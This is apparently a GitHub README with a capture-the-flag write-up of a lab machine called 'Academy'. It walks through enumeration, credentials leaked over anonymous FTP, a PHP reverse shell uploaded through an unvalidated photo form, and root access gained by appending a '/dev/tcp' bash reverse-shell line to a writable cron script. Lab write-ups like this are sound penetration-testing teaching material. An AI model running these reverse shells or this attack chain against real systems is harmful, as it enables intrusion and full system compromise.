Academy Machine
GitHub README
Academy Machine - Writeup
Enumeration
Nmap Scan
nmap -Pn -n -sT -sV <TARGET_IP>
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2
80/tcp open  http    Apache httpd 2.4.38 (Debian)
FTP - Port 21
Anonymous login is allowed.

nmap -sS -p 21 <TARGET_IP> -A
ftp <TARGET_IP>
# Username: anonymous
# Password: anonymous
Found file:

note.txt
get note.txt
cat note.txt
Content contains a database insert for a student:

StudentRegno: 10201321
Password Hash: cd73502828457d15655bbd7a63fb0bc8
StudentName: Rum Ham
The hash is MD5 and cracks to:

student
SSH - Port 22
nmap -sS -p 22 <TARGET_IP> -A
No useful information found for initial access.

HTTP - Port 80
Directory enumeration:

gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/big.txt
/academy     (Status: 301)
/phpmyadmin  (Status: 301)
Initial Access
Login to http://<TARGET_IP>/academy/ with the credentials found in FTP:

Username: 10201321
Password: student
Inside the student profile there is an Upload New Photo feature with no proper file type validation.

Uploaded a PHP reverse shell and started a listener:

nc -nvlp 4444
Got a shell as www-data:

whoami
# www-data

id
# uid=33(www-data) gid=33(www-data) groups=33(www-data)
Privilege Escalation
Checked kernel version and sudo:

uname -a
sudo -l
# bash: sudo: command not found
Checked cron jobs and found:

* * * * * root /home/grimmie/backup.sh
The script runs every minute as root, but it is writable:

cat /home/grimmie/backup.sh
#!/bin/bash
rm /tmp/backup.zip
zip -r /tmp/backup.zip /var/www/html/academy/includes
chmod 700 /tmp/backup.zip
Appended a reverse shell to the script:

echo 'bash -i >& /dev/tcp/<ATTACKER_IP>/8888 0>&1' >> /home/grimmie/backup.sh
chmod +x /home/grimmie/backup.sh
Started listener:

nc -nvlp 8888
After one minute, got root shell:

whoami
# root

id
# uid=0(root) gid=0(root) groups=0(root)
Summary
Anonymous FTP exposed credentials in note.txt
MD5 hash cracked to student
Authenticated file upload allowed PHP reverse shell
Writable cron script running as root led to privilege escalation

